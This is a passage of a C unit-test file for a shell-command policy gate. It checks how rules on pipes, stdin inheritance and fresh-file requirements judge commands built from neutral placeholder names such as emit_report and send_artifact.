  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "write_job jobs/alpha jobs/beta/out", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4857);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_pipe_descriptor_routes(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit_report");
  add_command_pattern(commands, "parse_report");
  add_command_pattern(commands, "inspect");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *report = command_policy("emit_report");
  st_policy_t *parse = command_policy("parse_report");
  sg_effect_rule_t rule = {
      .id = 148,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_DENY_IF,
      .first = {.kind = SG_EFFECT_PIPE_STDERR_TO_STDIN,
                .owner_policy = report,
                .peer_policy = parse},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "emit_report | parse_report", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "emit_report 2>diagnostics | parse_report", SG_EFFECT_NO_MATCH, 0,
        0);
  sg_effect_result_t got = check(gate, "emit_report 2>&1 | parse_report",
                                 SG_EFFECT_MATCH, SG_VERDICT_DENY, 148);
  CHECK(graph.edges[got.first_edge].source_fd == 2);
  CHECK(graph.edges[got.first_edge].target_fd == 0);
  check(gate, "emit_report |& parse_report", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        148);
  check(gate, "emit_report 2>&1 | inspect; parse_report", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "emit_report 2>&1 | parse_report <fixture", SG_EFFECT_NO_MATCH, 0,
        0);

  rule.first.kind = SG_EFFECT_PIPE_STDOUT_TO_STDIN;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  got = check(gate, "emit_report | parse_report", SG_EFFECT_MATCH,
              SG_VERDICT_DENY, 148);
  CHECK(graph.edges[got.first_edge].source_fd == 1);
  check(gate, "emit_report 2>&1 >elsewhere | parse_report", SG_EFFECT_NO_MATCH,
        0, 0);
  sg_gate_free(gate);
  st_policy_free(parse);
  st_policy_free(report);
  st_policy_free(commands);
}

/* Compare the indexed join to an independent quadratic join over real
 * parser output. Keep separate command occurrences with identical names. */
static void test_pipe_stream_index(void) {
  const char *producer[] = {"",
                            " 2>&1",
                            " 2>side",
                            " 2>&1 >data",
                            " >data 2>&1",
                            " 2>&1 2>side",
                            " >data",
                            " 2>&-"};
  const char *consumer[] = {"", " <input", " <<<literal", " 0<&-", " 2>side"};
  for (size_t p = 0; p < sizeof(producer) / sizeof(*producer); ++p) {
    for (size_t c = 0; c < sizeof(consumer) / sizeof(*consumer); ++c) {
      for (unsigned flags = 0; flags < 4; ++flags) {
        char source[256];
        int n = snprintf(source, sizeof(source),
                         "%semit_report%s %s parse_report%s; "
                         "emit_report | parse_report",
                         flags & 2 ? "emit_report 2>&1 | inspect; " : "",
                         producer[p], flags & 1 ? "|&" : "|", consumer[c]);
        CHECK(n > 0 && (size_t)n < sizeof(source));
        CHECK(shell_dep_graph_parse(source, (size_t)n, "/project", NULL,
                                    &graph) == SHELL_DEP_OK);
        shell_dep_pipe_streams_t streams;
        uint16_t mate[SHELL_DEP_MAX_EDGES], oracle[2][SHELL_DEP_MAX_EDGES];
        unsigned count[2] = {0, 0};
        shell_dep_pipe_streams_build(&graph, &streams);
        shell_dep_pipe_stream_mates(&graph, &streams, mate);
        /* All stages here are named simple commands, but redirected edges
         * can target a retained non-command endpoint. */
        for (uint32_t id = 0; id < graph.edge_count; ++id) {
          const shell_dep_edge_t *e = &graph.edges[id];
          if (e->type == SHELL_EDGE_PIPE &&
              (e->source_fd == 1 || e->source_fd == 2) && e->target_fd == 0 &&
              graph.nodes[e->from].type == SHELL_NODE_CMD &&
              graph.nodes[e->to].type == SHELL_NODE_CMD) {
            unsigned k = e->source_fd - 1u;
            oracle[k][count[k]++] = (uint16_t)id;
          }
        }
        for (unsigned k = 0; k < 2; ++k) {
          CHECK(streams.count[k] == count[k]);
          for (unsigned j = 0; j < count[k]; ++j) {
            unsigned id = oracle[k][j];
            CHECK(shell_dep_pipe_stream_edge(&streams, k, j) == id);
            unsigned expected = 0;
            for (unsigned m = 0; m < count[k ^ 1u]; ++m) {
              unsigned other = oracle[k ^ 1u][m];
              if (graph.edges[other].from == graph.edges[id].from &&
                  graph.edges[other].to == graph.edges[id].to) {
                expected = other + 1u;
                break;
              }
            }
            CHECK(mate[id] == expected);
          }
        }
      }
    }
  }
}

static void test_stdout_only_pipe(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit_report");
  add_command_pattern(commands, "parse_report");
  add_command_pattern(commands, "inspect");
  add_command_pattern(commands, "emit_report *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *producer = command_policy("emit_report");
  st_policy_t *consumer = command_policy("parse_report");
  sg_effect_rule_t rule = {
      .id = 805,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_PIPE_STDOUT_ONLY,
      .first = {.kind = SG_EFFECT_PIPE_STDOUT_TO_STDIN,
                .owner_policy = producer,
                .peer_policy = consumer},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "emit_report | parse_report", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "emit_report 2>diagnostics | parse_report", SG_EFFECT_NO_MATCH, 0,
        0);
  sg_effect_result_t both = check(gate, "emit_report 2>&1 | parse_report",
                                  SG_EFFECT_MATCH, SG_VERDICT_DENY, 805);
  CHECK(graph.edges[both.first_edge].source_fd == 1);
  CHECK(graph.edges[both.second_edge].source_fd == 2);
  CHECK(graph.edges[both.first_edge].target_fd == 0 &&
        graph.edges[both.second_edge].target_fd == 0);
  CHECK(graph.edges[both.first_edge].from == both.first_owner &&
        graph.edges[both.second_edge].from == both.first_owner);
  CHECK(graph.edges[both.first_edge].to == both.second_owner &&
        graph.edges[both.second_edge].to == both.second_owner);
  sg_effect_result_t diagnostic =
      check(gate, "emit_report 2>&1 >elsewhere | parse_report", SG_EFFECT_MATCH,
            SG_VERDICT_DENY, 805);
  CHECK(graph.edges[diagnostic.first_edge].source_fd == 2 &&
        diagnostic.second_edge == UINT32_MAX);
  check(gate, "emit_report >elsewhere 2>&1 | parse_report", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "emit_report |& parse_report", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        805);
  check(gate, "emit_report 2>diagnostics |& parse_report", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 805);
  check(gate, "emit_report 2>&1 | parse_report <fixture", SG_EFFECT_NO_MATCH, 0,
        0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_HERESTRING) == SG_OK);
  check(gate, "emit_report 2>&1 | parse_report <<<fixture", SG_EFFECT_NO_MATCH,
        0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT) == SG_OK);
  check(gate, "emit_report 2>&1 | parse_report 0<&-", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "emit_report 2>&1 | inspect | parse_report", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "emit_report | inspect 2>&1 | parse_report", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "parse_report 2>&1 | emit_report", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "emit_report 2>&1 | inspect; emit_report | parse_report",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "emit_report | parse_report; emit_report 2>&1 | parse_report",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 805);
  rule.first.peer_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.peer_policy = consumer;
  rule.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.owner_policy = producer;
  rule.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.join = 0;
  rule.second.kind = SG_EFFECT_COMMAND;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.second.kind = SG_EFFECT_NONE;
  rule.first.kind = SG_EFFECT_PIPE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.kind = SG_EFFECT_PIPE_STDOUT_TO_STDIN;
  check(gate, "emit_report |& parse_report", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        805);
  check(gate, "emit_report \"$format\" 2>&1 | parse_report", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 805);
  check(gate, "emit_report \"$format\" 2>&1 | inspect", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "emit_report \"$format\" 2>diagnostics | parse_report",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_rule_t paired[] = {rule, rule};
  paired[0].id = 806;
  paired[0].outcome = SG_VERDICT_NEEDS_REASON;
  paired[1].id = 807;
  paired[1].outcome = SG_VERDICT_DENY_ESCALATE;
  CHECK(sg_gate_set_effect_rules(gate, paired, 2) == SG_OK);
  check(gate, "emit_report |& parse_report", SG_EFFECT_MATCH,
        SG_VERDICT_DENY_ESCALATE, 807);
  sg_deciding_policy_t origin = sg_result_deciding_policy(&result);
  CHECK(origin.kind == SG_DECIDING_POLICY_EFFECT &&
        origin.effect_rule_id == 807);
  check(gate, "emit_report \"$format\" |& parse_report", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY_ESCALATE, 807);
  origin = sg_result_deciding_policy(&result);
  CHECK(origin.kind == SG_DECIDING_POLICY_EFFECT &&
        origin.effect_rule_id == 807);
  const char mixed[] = "emit_report |& parse_report";
  const char env[] = "REPORT_LOCALE=C";
  sg_effect_rule_t cooperation[] = {
      {.id = 808,
       .outcome = SG_VERDICT_DENY_ESCALATE,
       .action = SG_EFFECT_REQUIRE_PIPE_ENV_LITERAL,
       .first = {.kind = SG_EFFECT_COMMAND_ENV_LITERAL,
                 .environment_assignment = env,
                 .environment_assignment_length = sizeof(env) - 1,
                 .owner_policy = producer},
       .second = {.kind = SG_EFFECT_COMMAND_ENV_LITERAL,
                  .environment_assignment = env,
                  .environment_assignment_length = sizeof(env) - 1,
                  .owner_policy = consumer}},
      rule,
  };
  CHECK(sg_gate_set_effect_rules(gate, cooperation, 2) == SG_OK);
  check(gate, mixed, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY_ESCALATE, 808);
  check(gate, "REPORT_LOCALE=C emit_report |& REPORT_LOCALE=C parse_report",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 805);
  check(gate, "REPORT_LOCALE=C emit_report | REPORT_LOCALE=C parse_report",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(consumer);
  st_policy_free(producer);
  st_policy_free(commands);
}

static void test_inherited_stdin(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("scan_input");
  add_command_pattern(commands, "feed_input");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *scan = command_policy("scan_input");
  sg_effect_rule_t rule = {
      .id = 149,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_DENY_IF,
      .first = {.kind = SG_EFFECT_INHERITED_STDIN, .owner_policy = scan},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_result_t got =
      check(gate, "scan_input", SG_EFFECT_MATCH, SG_VERDICT_DENY, 149);
  const shell_dep_edge_t *edge = &graph.edges[got.first_edge];
  CHECK(edge->type == SHELL_EDGE_READ && edge->target_fd == 0);
  CHECK(graph.nodes[edge->from].type == SHELL_NODE_FD);
  check(gate, "scan_input <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "scan_input </dev/null", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "feed_input | scan_input", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "feed_input; scan_input <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "feed_input <fixture; scan_input", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 149);
  rule.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(scan);
  st_policy_free(commands);
}

static void test_fresh_file_policy(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("build_artifact *");
  add_command_pattern(commands, "send_artifact *");
  add_command_pattern(commands, "rewrite_artifact *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *build = command_policy("build_artifact *");
  st_policy_t *send = command_policy("send_artifact *");
  const sg_effect_operand_model_t producer = {
      .shape_policy = build,
      .command = OPERAND_TEXT("build_artifact"),
      .argument = 1,
  };
  const sg_effect_operand_model_t consumer = {
      .shape_policy = send,
      .command = OPERAND_TEXT("send_artifact"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 150,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .path = "/project/artifact",
                .path_length = sizeof("/project/artifact") - 1,
                .owner_policy = send,
                .operand_model = &consumer},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .path = "/project/artifact",
                 .path_length = sizeof("/project/artifact") - 1,
                 .owner_policy = build,
                 .operand_model = &producer},
      .join = SG_EFFECT_JOIN_FILE,
      .action = SG_EFFECT_REQUIRE_FRESH_FILE,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check(gate,
        "build_artifact artifact && { ! [[ -n ready ]] >receipt && "
        "probe >artifact; send_artifact artifact; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "build_artifact artifact && { [[ -z ready ]] >artifact || "
        "send_artifact artifact; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 150);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT) == SG_OK);
  const char *const covered[] = {
      "build_artifact ./artifact && send_artifact /project/artifact",
      ("if probe; then build_artifact artifact; "
       "else build_artifact artifact; fi && send_artifact artifact"),
      "send_artifact unrelated",
      "false && send_artifact artifact",
      "build_artifact artifact && { false && probe >artifact; "
      "send_artifact artifact; }",
      "build_artifact artifact && send_artifact artifact >receipt",
      "probe >artifact; build_artifact artifact && send_artifact artifact",
      "build_artifact artifact && { send_artifact artifact; probe >artifact; }",
      "if probe; then build_artifact artifact && send_artifact artifact; "
      "else probe >artifact; fi",
      "build_artifact artifact >artifact && send_artifact artifact",
  };
  for (size_t i = 0; i < sizeof(covered) / sizeof(*covered); ++i)
    check(gate, covered[i], SG_EFFECT_NO_MATCH, 0, 0);
  const char *const missing[] = {
      "send_artifact artifact",
      "build_artifact artifact && { true && probe >artifact; "
      "send_artifact artifact; }",
      "build_artifact artifact && { false >artifact || send_artifact "
      "artifact; }",
      "build_artifact other && send_artifact artifact",
      "build_artifact artifact; send_artifact artifact",
      ("build_artifact artifact && { build_artifact artifact "
       "|| send_artifact artifact; }"),
      "build_artifact artifact && { probe >artifact; send_artifact artifact; }",
      "build_artifact artifact | send_artifact artifact",
      "build_artifact artifact && { probe >artifact <config || send_artifact "
      "artifact; }",
      "build_artifact artifact && { { probe; } >artifact; send_artifact "
      "artifact; }",
      "build_artifact artifact && send_artifact artifact >artifact",
      "build_artifact artifact && send_artifact \"$artifact\"",
  };
  for (size_t i = 0; i < sizeof(missing) / sizeof(*missing); ++i) {
    sg_effect_result_t got =
        check(gate, missing[i], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 150);
    CHECK(graph.nodes[got.first_owner].cmd.token_lens[0] == 13);
    CHECK(!memcmp(graph.nodes[got.first_owner].cmd.tokens[0], "send_artifact",
                  13));
  }
  /* All three flow consumers use one index in this evaluation. Preserve
   * the winning rule when one or several obligations remain unproved. */
  sg_effect_rule_t compound[] = {rule, rule, rule};
  compound[0].id = 148;
  compound[0].action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET;
  compound[0].first = rule.second;
  compound[0].first.path = NULL;
  compound[0].first.path_length = 0;
  compound[0].second = (sg_effect_clause_t){0};
  compound[0].join = 0;
  compound[1].id = 149;
  compound[1].action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT;
  compound[1].first = rule.second;
  compound[1].second = rule.first;
  CHECK(sg_gate_set_effect_rules(gate, compound, 3) == SG_OK);
  check(gate, "build_artifact artifact && send_artifact artifact",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "send_artifact artifact", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        150);
  check(gate, "build_artifact artifact", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        149);
  check(gate, "build_artifact artifact; build_artifact other",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 148);
  /* A different path changes the clobber seeds; a different producer
   * policy changes the return cuts even for the same path. */
  sg_effect_rule_t paired[] = {rule, rule};
  paired[1].id = 151;
  paired[1].first.path = paired[1].second.path = "/project/other";
  paired[1].first.path_length = paired[1].second.path_length =
      sizeof("/project/other") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, paired, 2) == SG_OK);
  check(gate,
        "build_artifact artifact && send_artifact artifact; "
        "build_artifact other && { probe >other; send_artifact other; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 151);
  paired[1] = rule;
  paired[1].id = 151;
  CHECK(sg_gate_set_effect_rules(gate, paired, 2) == SG_OK);
  check(gate, "build_artifact artifact && send_artifact artifact",
        SG_EFFECT_NO_MATCH, 0, 0);
  paired[1].second.owner_policy = send;
  CHECK(sg_gate_set_effect_rules(gate, paired, 2) == SG_OK);
  check(gate, "build_artifact artifact && send_artifact artifact",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 151);
  st_policy_t *rewrite = command_policy("rewrite_artifact *");
  char writer_name[] = "rewrite_artifact";
  sg_effect_operand_model_t writer = {
      .shape_policy = rewrite,
      .command = {writer_name, sizeof(writer_name) - 1},
      .argument = 1,
  };
  sg_effect_clause_t invalidator = {
      .kind = SG_EFFECT_COMMAND_FILE_OPERAND,
      .owner_policy = rewrite,
      .operand_model = &writer,
  };
  rule.invalidating_write = &invalidator;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "build_artifact artifact && { rewrite_artifact artifact; "
        "send_artifact artifact; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 150);
  check(gate,
        "build_artifact artifact && { rewrite_artifact elsewhere; "
        "send_artifact artifact; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "build_artifact artifact && { rewrite_artifact artifact "
        "|| send_artifact artifact; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 150);
  check(gate,
        "build_artifact artifact && { ! rewrite_artifact artifact "
        "&& send_artifact artifact; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 150);
  check(gate,
        "build_artifact artifact && { rewrite_artifact artifact; "
        "build_artifact artifact && send_artifact artifact; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "build_artifact artifact && { rewrite_artifact artifact; "
        "build_artifact artifact || send_artifact artifact; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 150);
  check(gate,
        "build_artifact artifact && { send_artifact artifact; "
        "rewrite_artifact artifact; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "build_artifact artifact && { if probe; then "
        "rewrite_artifact artifact; else send_artifact artifact; fi; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "build_artifact artifact && { if probe; then "
        "rewrite_artifact artifact; fi; send_artifact artifact; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 150);
  check(gate,
        "build_artifact artifact && { rewrite_artifact \"$target\"; "
        "send_artifact artifact; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 150);
  check(gate,
        "build_artifact artifact && { rewrite_artifact \"$target\"; "
        "build_artifact artifact && send_artifact artifact; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  /* Alternate hypotheses over the same source. Reuse an equal selector,
   * but do not reuse its proof on a different file or for a different
   * declared operation merely because the owner policy is the same. */
  sg_effect_clause_t same = invalidator;
  sg_effect_operand_model_t same_model = writer;
  same.operand_model = &same_model;
  sg_effect_rule_t batch[] = {rule, rule, rule};
  batch[1].id = 151;
  batch[1].invalidating_write = &same;
  batch[2].id = 152;
  batch[2].first.path = batch[2].second.path = "/project/elsewhere";
  batch[2].first.path_length = batch[2].second.path_length =
      sizeof("/project/elsewhere") - 1;
  CHECK(sg_gate_set_effect_rules(gate, batch, 3) == SG_OK);
  check(gate,
        "build_artifact artifact && send_artifact artifact; "
        "build_artifact elsewhere && { rewrite_artifact elsewhere; "
        "send_artifact elsewhere; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 152);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 152);
  same_model.file_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("target=");
  batch[0].invalidating_write = &invalidator;
  batch[1].invalidating_write = &same;
  CHECK(sg_gate_set_effect_rules(gate, batch, 2) == SG_OK);
  check(gate,
        "build_artifact artifact && { rewrite_artifact target=artifact; "
        "send_artifact artifact; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 151);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  invalidator.path = "/project/artifact";
  invalidator.path_length = sizeof("/project/artifact") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  invalidator.path = NULL;
  invalidator.path_length = 0;
  invalidator.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  invalidator.owner_policy = rewrite;
  rule.action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.action = SG_EFFECT_REQUIRE_FRESH_FILE;
  /* Failed installs left a private copy of the previously valid rule. */
  invalidator.operand_model = NULL;
  writer.command.length = 0;
  writer_name[0] = 'X';
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  check(gate,
        "build_artifact artifact && { rewrite_artifact artifact; "
        "send_artifact artifact; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 150);
  sg_gate_free(gate);
  st_policy_free(rewrite);
  st_policy_free(send);
  st_policy_free(build);
  st_policy_free(commands);
}

static void test_keyed_fresh_file(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("assemble *");
  add_command_pattern(commands, "submit *");
  add_command_pattern(commands, "replace_artifact *");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *build = command_policy("assemble *");
  st_policy_t *send = command_policy("submit *");
  st_policy_t *replace = command_policy("replace_artifact *");
  const sg_effect_operand_model_t producer = {.shape_policy = build,
                                              .command =
                                                  OPERAND_TEXT("assemble"),
                                              .argument = 1};
  const sg_effect_operand_model_t consumer = {
      .shape_policy = send, .command = OPERAND_TEXT("submit"), .argument = 1};
  const sg_effect_operand_model_t writer = {
      .shape_policy = replace,
      .command = OPERAND_TEXT("replace_artifact"),
      .argument = 1};
  const sg_effect_clause_t clobber = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                                      .owner_policy = replace,
                                      .operand_model = &writer};
  sg_effect_rule_t rule = {
      .id = 822,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_FRESH_FILE,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .owner_policy = send,
                .operand_model = &consumer},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = build,
                 .operand_model = &producer},
      .join = SG_EFFECT_JOIN_FILE,
      .invalidating_write = &clobber,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "assemble ./alpha && assemble beta && "
        "{ submit /project/alpha; submit ./beta; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t wrong =
      check(gate, "assemble alpha && { submit alpha; submit beta; }",
            SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  const shell_dep_cmd_t *bad = &graph.nodes[wrong.first_owner].cmd;
  CHECK(bad->token_count == 2 && bad->token_lens[1] == 4 &&
        !memcmp(bad->tokens[1], "beta", 4));
  check(gate,
        "if probe; then assemble alpha && submit alpha; "
        "else assemble beta && submit beta; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then assemble alpha; else assemble beta; fi "
        "&& { submit alpha; submit beta; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  check(gate, "! assemble alpha && submit alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 822);
  check(gate, "assemble alpha && { assemble alpha || submit alpha; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  check(gate,
        "assemble alpha && assemble beta && "
        "{ probe >alpha 2>beta; assemble alpha && submit beta; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  check(gate,
        "assemble alpha && assemble beta && "
        "{ probe >elsewhere; submit beta; submit alpha; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "assemble alpha && { probe >alpha <config || submit alpha; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  check(gate, "assemble alpha && submit alpha >receipt", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "assemble alpha && submit alpha >alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 822);
  check(gate,
        "assemble alpha && assemble beta && "
        "{ replace_artifact beta; submit alpha; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "assemble alpha && assemble beta && "
        "{ replace_artifact beta || submit beta; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  check(gate,
        "assemble alpha && assemble beta && "
        "{ replace_artifact beta; assemble beta && "
        "{ submit alpha; submit beta; }; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "assemble alpha && assemble beta && "
        "{ replace_artifact \"$path\"; assemble alpha && submit beta; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  check(gate,
        "assemble alpha && assemble beta && "
        "{ replace_artifact \"$path\"; assemble alpha && submit alpha; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "assemble alpha && { submit alpha; } >alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 822);
  check(gate, "assemble alpha && { submit alpha; } <alpha", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "assemble alpha && { probe >>alpha; submit alpha; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  check(gate,
        "assemble alpha && { probe >>alpha; assemble alpha && submit alpha; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "assemble alpha && { replace_artifact \"$path\"; submit alpha; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  check(gate,
        "assemble alpha && { if probe; then replace_artifact alpha; false; "
        "fi && submit alpha; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "assemble alpha && submit \"$path\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 822);
  check(gate, "assemble alpha | submit alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 822);
  sg_effect_rule_t batch[] = {rule, rule, rule};
  batch[0].id = 823;
  batch[1].id = 824;
  batch[2].id = 825;
  batch[0].invalidating_write = NULL;
  batch[1].invalidating_write = NULL;
  CHECK(sg_gate_set_effect_rules(gate, batch, 3) == SG_OK);
  check(gate,
        "assemble alpha && assemble beta && "
        "{ replace_artifact beta; submit alpha; submit beta; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 825);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 825);
  check(gate,
        "assemble alpha && assemble beta && "
